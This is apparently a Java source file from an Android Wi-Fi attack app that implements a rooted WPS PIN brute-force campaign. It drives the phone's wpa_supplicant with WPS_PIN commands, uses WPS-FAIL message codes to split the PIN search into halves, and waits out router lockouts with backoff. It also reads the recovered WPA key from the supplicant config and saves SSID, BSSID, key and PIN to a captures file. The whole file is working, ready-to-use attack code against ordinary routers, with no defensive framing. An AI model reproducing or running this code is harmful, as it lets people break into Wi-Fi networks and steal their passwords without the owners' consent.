package opx.wifi.engine.attacks;

import android.content.Context;

import opx.wifi.AppLog;
import opx.wifi.engine.RootSupplicant;
import opx.wifi.engine.chips.PythonChip;
import opx.wifi.engine.crack.WpsPinDb;
import opx.wifi.engine.crack.WpsPins;
import opx.wifi.engine.dot11.Mac;
import opx.wifi.engine.dot11.wsc.WscCrypto;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.File;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.util.ArrayList;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;

/**
 * Rooted WPS PIN sweep through the phone's own {@code wpa_supplicant}, in plain managed mode.
 * <p>
 * No monitor mode and no frame injection are needed: the stock supplicant on the internal WiFi
 * interface runs the whole association and EAP-WSC exchange, and {@link RootSupplicant} relays
 * its control socket. {@code WPS_PIN <bssid> <pin>} starts one attempt; {@code WPS-SUCCESS}
 * means the PIN is right and the received key is read back from the supplicant's config file.
 * {@code WPS-FAIL msg=8} (M4 R-Hash1 failed) means the first half was wrong, {@code msg=10}
 * (M6 R-Hash2 failed) means the first half was right and the second half is wrong, so the same
 * 4+3+checksum sweep as the monitor-mode campaign recovers the PIN in about 11,000 tries.
 * <p>
 * This is the native port of the supplicant campaign that used to run in Python
 * ({@code opx_wps_sup}); the sweep, the lock backoff and the vault file are the same.
 */
public final class WpsSupplicantCampaign extends Campaign {

    private static final long ATTEMPT_TIMEOUT_MS = 25_000L;
    private static final int TIMEOUT_RETRIES = 1;
    private static final int REFUSAL_BAIL = 3;
    private static final int MAX_LOCKS_NO_PROGRESS = 5;
    private static final long NAP_STEP_MS = 250L;

    private final Context context;
    private final RootSupplicant bridge;
    private final String ssid;
    private final List<String> commonPins;
    private final Set<String> deadFirstHalves = new LinkedHashSet<>();
    private final LockTracker lock = new LockTracker();

    private String phase = "common";     // common | first_half | second_half | done | failed
    private int commonIndex;
    private int p1Index;
    private int p2Index;
    private String firstHalf;
    private String skipMiddle;
    private String foundPin;
    private String foundPsk;
    private int attempts;
    private int tested;
    private String status = "idle";       // idle | running | locked | found | failed | stopped | error
    private String failReason = "";
    private Events events;

    public WpsSupplicantCampaign(Context context, RootSupplicant bridge, String bssid,
                                 String ssid) {
        super(null, bssid, new JSONObject());
        this.context = context.getApplicationContext();
        this.bridge = bridge;
        this.ssid = ssid == null ? "" : ssid;
        this.commonPins = candidatePins(this.context, bssid, this.ssid);
    }

    @Override
    public String kind() {
        return "pin";
    }

    public boolean found() {
        return foundPin != null;
    }

    public String psk() {
        return foundPsk == null ? "" : foundPsk;
    }

    @Override
    public String summary() {
        if (foundPin != null) {
            return "WPS PIN found: " + foundPin
                    + (foundPsk != null && !foundPsk.isEmpty() ? "  PSK: " + foundPsk : "");
        }
        if (!failReason.isEmpty()) return failReason;
        return "WPS PIN sweep finished without a match";
    }

    /** Extra {@code keys} array for the monitor's result block: the recovered PSK. */
    public JSONArray resultKeys() {
        JSONArray keys = new JSONArray();
        if (foundPsk != null && !foundPsk.isEmpty()) keys.put(foundPsk);
        return keys;
    }

    // ---------------------------------------------------------------- keyspace

    /** Common/default candidates first (database PINs, SSID patterns, vendor formulas). */
    private static List<String> candidatePins(Context context, String bssid, String ssid) {
        Set<String> pins = new LinkedHashSet<>();
        try {
            WpsPinDb.Db db = WpsPinDb.load(context);
            pins.addAll(WpsPins.forTarget(db, Mac.of(bssid), null, null, null));
        } catch (Exception ignored) {
            // An unreadable database or malformed BSSID still leaves the default list.
        }
        for (String pin : WpsPins.COMMON) pins.add(pin);
        return new ArrayList<>(pins);
    }

    /** An 8-digit PIN from a 4-digit first half, 3 free digits and the checksum digit. */
    static String fullPin(String first4, String middle3) {
        String seven = first4 + middle3;
        int raw;
        try {
            raw = Integer.parseInt(seven);
        } catch (NumberFormatException bad) {
            return seven + "0";
        }
        return seven + WscCrypto.pinChecksum(raw);
    }

    private String nextPin() {
        if ("common".equals(phase)) {
            while (commonIndex < commonPins.size()) {
                String candidate = commonPins.get(commonIndex);
                if (candidate == null || candidate.length() < 4) {
                    commonIndex++;
                    continue;
                }
                if (deadFirstHalves.contains(candidate.substring(0, 4))) {
                    commonIndex++;
                    continue;
                }
                return candidate;
            }
            phase = "first_half";
        }
        if ("first_half".equals(phase)) {
            while (p1Index < 10000) {
                String first4 = String.format(Locale.US, "%04d", p1Index);
                if (deadFirstHalves.contains(first4)) {
                    p1Index++;
                    continue;
                }
                return fullPin(first4, "000");
            }
            phase = "failed";
            return null;
        }
        if ("second_half".equals(phase) && firstHalf != null) {
            while (p2Index < 1000) {
                String middle = String.format(Locale.US, "%03d", p2Index);
                if (middle.equals(skipMiddle)) {
                    p2Index++;
                    continue;
                }
                return fullPin(firstHalf, middle);
            }
            phase = "failed";
            return null;
        }
        return null;
    }

    // ---------------------------------------------------------------- supplicant reply parsing

    /** The network key ({@code psk=} / {@code wep_key0=}) the supplicant saved after WPS. */
    static String pskFromConfig(String text) {
        if (text == null || text.isEmpty()) return "";
        String key = "";
        boolean inside = false;
        for (String raw : text.split("\\r?\\n")) {
            String line = raw.trim();
            if (line.startsWith("network={")) {
                inside = true;
                key = "";
                continue;
            }
            if (!inside) continue;
            if ("}".equals(line)) {
                if (!key.isEmpty()) return key;
                inside = false;
                continue;
            }
            if (line.startsWith("psk=")) {
                String candidate = unquote(line.substring(4));
                if (!candidate.isEmpty()) key = candidate;
            } else if (line.startsWith("wep_key0=")) {
                String candidate = unquote(line.substring(9));
                if (!candidate.isEmpty() && key.isEmpty()) key = candidate;
            }
        }
        return key;
    }

    private static String unquote(String value) {
        String text = value == null ? "" : value.trim();
        if (text.length() >= 2 && text.startsWith("\"") && text.endsWith("\"")) {
            return text.substring(1, text.length() - 1);
        }
        return text;
    }

    /** One {@code WPS_PIN} attempt's result as reported by the supplicant. */
    static final class Outcome {
        final String kind;
        final String psk;
        final String detail;
        final Integer configError;

        Outcome(String kind, String psk, String detail, Integer configError) {
            this.kind = kind;
            this.psk = psk == null ? "" : psk;
            this.detail = detail == null ? "" : detail;
            this.configError = configError;
        }
    }

    /** Map one supplicant event line to its outcome, or {@code null} kind when unrelated. */
    static Outcome classifyEvent(String line) {
        String text = line == null ? "" : line.trim();
        if (text.isEmpty()) return new Outcome(null, "", "", null);
        if (text.startsWith("<")) {
            int end = text.indexOf('>');
            if (end != -1) text = text.substring(end + 1).trim();
        }
        if (text.startsWith("ERROR ")) {
            return new Outcome("error", "", text.substring(6).trim(), null);
        }
        if (text.startsWith("WPS-SUCCESS")) {
            return new Outcome("success", "", "", null);
        }
        if (text.startsWith("WPS-TIMEOUT")) {
            return new Outcome("timeout", "", "WPS timed out", null);
        }
        if (!text.startsWith("WPS-FAIL")) return new Outcome(null, "", "", null);

        String msg = null;
        Integer configError = null;
        String configText = null;
        for (String part : text.split("\\s+")) {
            int eq = part.indexOf('=');
            if (eq <= 0) continue;
            String name = part.substring(0, eq);
            String value = part.substring(eq + 1);
            if ("msg".equals(name)) {
                msg = value;
            } else if ("config_error".equals(name)) {
                configText = value;
                try {
                    configError = Integer.parseInt(value);
                } catch (NumberFormatException ignored) {
                    configError = null;
                }
            }
        }
        String detail = "WPS-FAIL msg=" + (msg == null ? "?" : msg)
                + " config_error=" + (configText == null ? "?" : configText);
        if (configError != null && configError == 15) {
            return new Outcome("locked", "", "WPS setup locked (config_error 15)", 15);
        }
        if (configError != null && configError == 16) {
            return new Outcome("timeout", "", detail, 16);
        }
        if ("7".equals(msg) || "8".equals(msg)) {
            // NACK after our M3 or failed M4 R-Hash1 check: first half wrong.
            return new Outcome("first_half_wrong", "", detail, configError);
        }
        if ("9".equals(msg) || "10".equals(msg)) {
            // NACK after our M5 or failed M6 R-Hash2 check: first half was right.
            return new Outcome("second_half_wrong", "", detail, configError);
        }
        if ("11".equals(msg) || "12".equals(msg)) {
            return new Outcome("refused", "", detail, configError);
        }
        if (msg == null || "0".equals(msg)) {
            return new Outcome("timeout", "", detail, configError);
        }
        return new Outcome("refused", "", detail, configError);
    }

    // ---------------------------------------------------------------- the sweep

    @Override
    protected void run(Events events) throws Exception {
        this.events = events;
        synchronized (this) {
            status = "running";
        }
        try {
            String iface;
            try {
                iface = bridge.start();
            } catch (Exception exc) {
                status = "error";
                failReason = "wpa_supplicant could not start: " + exc.getMessage();
                say(failReason);
                return;
            }
            say("WPS supplicant started on " + iface + " (no monitor mode needed)");
            if (bssid != null && !bssid.isEmpty()) {
                say("Target " + (ssid.isEmpty() ? "?" : ssid) + " (" + bssid + ")");
            }
            command("SCAN");
            nap(2000);

            int consecutiveRefusals = 0;
            int locksWithoutProgress = 0;
            int timeouts = 0;
            while (!shouldStop()) {
                String pin = nextPin();
                if (pin == null) {
                    if ("failed".equals(phase) && failReason.isEmpty()) {
                        failReason = "WPS PIN sweep exhausted its candidates";
                    }
                    status = foundPin != null ? "found" : "failed";
                    if (foundPin == null) say("WPS PIN sweep finished without a match");
                    break;
                }
                attempts++;
                Outcome outcome = attempt(pin);
                if (shouldStop()) break;
                String kind = outcome.kind;

                if ("locked".equals(kind)) {
                    locksWithoutProgress++;
                    if (locksWithoutProgress > MAX_LOCKS_NO_PROGRESS) {
                        status = "failed";
                        failReason = "WPS locked for " + MAX_LOCKS_NO_PROGRESS
                                + " cycles without PIN progress";
                        break;
                    }
                    lock.noteSetupLocked();
                    waitLock(lock.backoff());
                    continue;
                }

                if ("refused".equals(kind) || "start_failed".equals(kind) || "error".equals(kind)) {
                    consecutiveRefusals++;
                    if ("error".equals(kind) && outcome.detail.contains("helper stopped")) {
                        status = "error";
                        failReason = outcome.detail;
                        say(outcome.detail);
                        break;
                    }
                    say(pin + " -> " + (outcome.detail.isEmpty() ? kind : outcome.detail));
                    if (consecutiveRefusals >= REFUSAL_BAIL) {
                        status = "failed";
                        failReason = outcome.detail.isEmpty()
                                ? "AP refused WPS before M1" : outcome.detail;
                        break;
                    }
                    nap(1000);
                    continue;
                }
                consecutiveRefusals = 0;

                if ("timeout".equals(kind)) {
                    timeouts++;
                    if (timeouts <= TIMEOUT_RETRIES) continue;
                    timeouts = 0;
                    kind = "second_half".equals(phase) ? "second_half_wrong" : "first_half_wrong";
                } else {
                    timeouts = 0;
                }

                locksWithoutProgress = 0;
                lock.noteProgress();
                tested++;

                if ("success".equals(kind)) {
                    foundPin = pin;
                    foundPsk = outcome.psk;
                    phase = "done";
                    status = "found";
                    say("WPS PIN found: " + pin
                            + (outcome.psk.isEmpty() ? "" : "  PSK: " + outcome.psk));
                    saveResult();
                    break;
                }

                if ("second_half_wrong".equals(kind)) {
                    if (!"second_half".equals(phase)) {
                        firstHalf = pin.substring(0, 4);
                        phase = "second_half";
                        p2Index = 0;
                        skipMiddle = pin.substring(4, 7);
                        say(pin + " -> first half OK (" + firstHalf + "????)");
                    } else {
                        p2Index++;
                        if (p2Index % 25 == 0) {
                            say("second half " + p2Index + "/1000 (first half " + firstHalf + ")");
                        }
                    }
                } else { // first_half_wrong
                    if ("common".equals(phase)) {
                        deadFirstHalves.add(pin.substring(0, 4));
                        commonIndex++;
                        say(pin + " -> wrong");
                    } else if ("first_half".equals(phase)) {
                        p1Index++;
                        if (p1Index % 25 == 0) {
                            say("first half " + p1Index + "/10000 tested");
                        }
                    } else if ("second_half".equals(phase)) {
                        deadFirstHalves.add(pin.substring(0, 4));
                        firstHalf = null;
                        skipMiddle = null;
                        p2Index = 0;
                        phase = "common";
                        say("first half no longer valid; back to the common PINs");
                    }
                }
            }
            if (shouldStop() && "running".equals(status)) status = "stopped";
            if ("running".equals(status)) status = "failed";
        } finally {
            try {
                bridge.stop();
            } catch (Exception failed) {
                AppLog.info("OpxWpsSupp", "stopping the supplicant: " + failed.getMessage());
            }
        }
    }

    private void waitLock(double seconds) {
        status = "locked";
        lock.beginLock();
        say("AP reports WPS locked - waiting " + Math.round(seconds) + "s");
        nap((long) (Math.max(0d, seconds) * 1000d));
        lock.endLock();
        command("WPS_CANCEL");
        if (!shouldStop()) status = "running";
    }

    private Outcome attempt(String pin) {
        String command = "WPS_PIN " + bssid + " " + pin;
        String reply = command(command);
        if (reply.isEmpty() || reply.startsWith("FAIL") || reply.startsWith("ERROR")) {
            // The AP may not be in the supplicant's BSS table yet: scan once and try again.
            command("SCAN");
            nap(2500);
            if (shouldStop()) return new Outcome("error", "", "stopped", null);
            reply = command(command);
            if (reply.isEmpty() || reply.startsWith("FAIL") || reply.startsWith("ERROR")) {
                command("WPS_CANCEL");
                return new Outcome("start_failed", "", "wpa_supplicant could not start WPS "
                        + "(AP not reachable or WPS busy)", null);
            }
        }
        long deadline = System.currentTimeMillis() + ATTEMPT_TIMEOUT_MS;
        Outcome outcome = null;
        while (!shouldStop() && System.currentTimeMillis() < deadline) {
            String line = bridge.pollEvent(200);
            sleep(10);
            if (line == null || line.isEmpty()) continue;
            Outcome parsed = classifyEvent(line);
            if (parsed.kind == null) continue;
            if ("success".equals(parsed.kind)) {
                outcome = new Outcome("success", readPsk(), "", null);
                break;
            }
            if ("timeout".equals(parsed.kind) || "error".equals(parsed.kind)) {
                outcome = parsed;
                break;
            }
            outcome = parsed;
            break;
        }
        if (outcome == null) {
            outcome = shouldStop()
                    ? new Outcome("error", "", "stopped", null)
                    : new Outcome("timeout", "", "no reply from the AP", null);
        }
        if (!"success".equals(outcome.kind)) command("WPS_CANCEL");
        return outcome;
    }

    private String readPsk() {
        for (int i = 0; i < 8; i++) {
            String text = "";
            try {
                text = bridge.readConfig();
            } catch (Exception failed) {
                AppLog.info("OpxWpsSupp", "reading the supplicant config: " + failed.getMessage());
            }
            String key = pskFromConfig(text);
            if (!key.isEmpty()) return key;
            nap(400);
        }
        return "";
    }

    private String command(String cmd) {
        try {
            String reply = bridge.command(cmd);
            return reply == null ? "" : reply.trim();
        } catch (Exception exc) {
            return "FAIL " + exc.getMessage();
        }
    }

    private void nap(long millis) {
        long end = System.currentTimeMillis() + Math.max(0L, millis);
        while (!shouldStop() && System.currentTimeMillis() < end) {
            long left = end - System.currentTimeMillis();
            sleep(Math.min(NAP_STEP_MS, Math.max(10L, left)));
        }
    }

    private void say(String line) {
        if (line == null || line.isEmpty()) return;
        log(events, line);
    }

    @Override
    protected void log(Events events, String line) {
        if (events == null) return;
        JSONObject entry = event("attack_log");
        try {
            // The monitor reads "line"; the plain campaign field name is kept too.
            entry.put("line", line).put("message", line);
        } catch (Exception ignored) {
            // Strings cannot fail to serialize.
        }
        events.emit(entry);
    }

    // ---------------------------------------------------------------- vault result

    /** Write the recovered credential next to the captures, then let the vault re-index. */
    private void saveResult() {
        if (foundPin == null || foundPsk == null || foundPsk.isEmpty()) return;
        try {
            File directory = new File(context.getFilesDir(), "captures");
            if (!directory.isDirectory()) directory.mkdirs();
            String base = safeSsid(ssid) + "_" + bssidToDashed(bssid);
            long epoch = System.currentTimeMillis() / 1000L;
            File target = new File(directory, base + "_" + epoch + "_wps_pin.txt");
            while (target.exists()) {
                epoch++;
                target = new File(directory, base + "_" + epoch + "_wps_pin.txt");
            }
            String body = "SSID: " + (ssid == null ? "" : ssid) + "\n"
                    + "BSSID: " + bssid + "\n"
                    + "PSK: " + foundPsk + "\n"
                    + "PIN: " + foundPin + "\n";
            Files.write(target.toPath(), body.getBytes(StandardCharsets.UTF_8));
            try {
                PythonChip.callIn("opx_wifi4", "refresh_captures");
            } catch (Throwable ignored) {
                // The capture index rebuilds on its next refresh anyway.
            }
            if (events != null) {
                JSONObject saved = event("capture_saved");
                saved.put("bssid", bssid).put("kind", "pin");
                events.emit(saved);
            }
        } catch (Exception failed) {
            AppLog.info("OpxWpsSupp", "saving the WPS credential: " + failed.getMessage());
        }
    }

    private static String safeSsid(String ssid) {
        String cleaned = ssid == null ? "" : ssid.replaceAll("[^A-Za-z0-9_-]", "_");
        if (cleaned.length() > 32) cleaned = cleaned.substring(0, 32);
        return cleaned.isEmpty() ? "hidden" : cleaned;
    }

    private static String bssidToDashed(String bssid) {
        return bssid == null ? "" : bssid.replace(':', '-').toLowerCase(Locale.US);
    }

    // ---------------------------------------------------------------- lock tracker

    /** Lockout backoff, ported from wifi4's {@code LockTracker}: wait toward the longest lock seen. */
    static final class LockTracker {
        static final int STRIKE_THRESHOLD = 3;
        static final double MIN_WAIT = 30.0;
        static final double MAX_WAIT = 360.0;
        static final double INITIAL_WAIT = 60.0;

        private int strikes;
        private long lockedSince;
        private final List<Double> observedDurations = new ArrayList<>();

        void noteProgress() {
            strikes = 0;
        }

        void noteSetupLocked() {
            strikes = STRIKE_THRESHOLD;
        }

        void beginLock() {
            if (lockedSince == 0L) lockedSince = System.currentTimeMillis();
        }

        void endLock() {
            if (lockedSince != 0L) {
                observedDurations.add((System.currentTimeMillis() - lockedSince) / 1000.0);
                lockedSince = 0L;
            }
            strikes = 0;
        }

        double backoff() {
            double learned = INITIAL_WAIT;
            if (!observedDurations.isEmpty()) {
                double longest = 0d;
                for (double d : observedDurations) longest = Math.max(longest, d);
                learned = longest * 1.1;
            }
            return Math.max(MIN_WAIT, Math.min(MAX_WAIT, learned));
        }
    }
}
